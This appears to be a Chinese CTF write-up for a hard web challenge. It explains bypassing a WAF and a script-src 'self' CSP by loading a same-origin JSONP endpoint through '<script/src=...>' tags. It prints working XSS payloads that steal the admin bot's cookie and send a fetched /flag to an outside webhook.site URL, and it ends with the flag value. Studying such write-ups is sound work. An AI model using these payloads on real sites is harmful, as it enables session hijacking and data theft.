---
title: 三真借宝法
categories:
  - 2026极客
  - Web
tags:
  - XSS
  - CSP
  - JSONP
description: web 困难
abbrlink: acf9f065
date: 2026-12-24 19:25:00
---

<!-- more -->

## 1. 注入点与过滤

- 页面有写帖和留言功能，猜测存在 XSS
- 先输入无害的 `<h1>` 标签，回显成功渲染，确认 HTML 注入点
- 输入 `<script>` 被 WAF 拦截
- 尝试在标签名末尾和 `>` 之间插入换行符绕过，失败；猜测正则匹配的是 `<script` 前半段
- 换事件属性触发也被拦截
- 换 `<svg>` 标签没有被拦截，但也没有弹窗
- 看响应头 CSP 是 `script-src 'self'`，内联脚本和外域脚本都被拦截，只能寻找同源脚本

## 2. 同源 JSONP 与标签绕过

- 发现 `/jsonp` 会把 `callback` 参数的值直接拼接到返回数据前，是可控的同源脚本
- `<script` 单独能通过，猜测 WAF 匹配的是带空格的常规 `<script ...>` 整段，所以 `<script src=` 也会被拦截
- HTML 标签名和属性之间允许用 `/` 代替空格作分隔符，构造：

```html
<script/src="/jsonp?callback=alert(1)//"></script/>
```

- 成功弹窗；`//` 把 JSONP 后面自动拼接的 `({...})` 注释掉，避免语法错误
- **原理**
  - 浏览器解析 HTML 时把 `<script/src="...">` 当成带 `src` 属性的 `script` 标签执行
  - WAF 正则只匹配 `<script ` 开头、`>` 结尾的常规写法，因此绕过规则

## 3. 打管理员 Cookie

- 写帖让 bot 访问，用立即执行函数当 callback，借用 JSONP 返回时自动拼接的 `()` 触发函数调用：

```javascript
(function(t){  var x = new XMLHttpRequest();
  x.open('POST', '/submit', false);
  x.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
  x.send('title=COOKIE&content=' + encodeURIComponent(document.cookie));
})
```

- 创建 `XMLHttpRequest` 向同源 `/submit` 发 POST；`false` 是同步请求，等请求发完再继续
- `Content-Type` 设为普通表单格式，`submit` 接口才能正确解析
- `encodeURIComponent` 对 cookie 编码，防止特殊符号破坏传参格式
- 提交到帖子的 payload1：

```html
<script/src="/jsonp?callback=(function(t)%7B%20%20var%20x%20%3D%20new%20XMLHttpRequest()%3B%0A%20%20x.open('POST'%2C%20'%2Fsubmit'%2C%20false)%3B%0A%20%20x.setRequestHeader('Content-Type'%2C%20'application%2Fx-www-form-urlencoded')%3B%0A%20%20x.send('title%3DCOOKIE%26content%3D'%20%2B%20encodeURIComponent(document.cookie))%3B%0A%7D)"></script/>
```

- bot 的 cookie 被写回帖子里，标题为 `COOKIE`：

![打回管理员 cookie](01-cookie-flag.png)

## 4. 直接外带 flag

- CSP 里 `img-src` 为 `* data:`，允许加载所有网站的图片；先同源请求 `/flag`，再用图片请求外带：

```javascript
fetch('/flag')
  .then(r => r.text())
  .then(t => {
    new Image().src = 'https://webhook.site/64767edb-a285-46aa-9c9b-08368d4d877c/leak?f=' + encodeURIComponent(t)
  });//
```

- 末尾 `//` 同样用于注释掉 JSONP 自动拼接的内容
- 提交 payload2：

```html
<script/src="/jsonp?callback=fetch('%2Fflag')%0A%20%20.then(r%20%3D%3E%20r.text())%0A%20%20.then(t%20%3D%3E%20%7B%0A%20%20%20%20new%20Image().src%20%3D%20'https%3A%2F%2Fwebhook.site%2F64767edb-a285-46aa-9c9b-08368d4d877c%2Fleak%3Ff%3D'%20%2B%20encodeURIComponent(t)%0A%20%20%7D)%3B%2F%2F"></script/>
```

- webhook 收到请求，查询参数 `f` 就是 flag：

![webhook 收到 flag](02-webhook-flag.png)

拿到 flag

`SYC{823e5c40-3292-4076-8ad2-e49698f0cccb}`
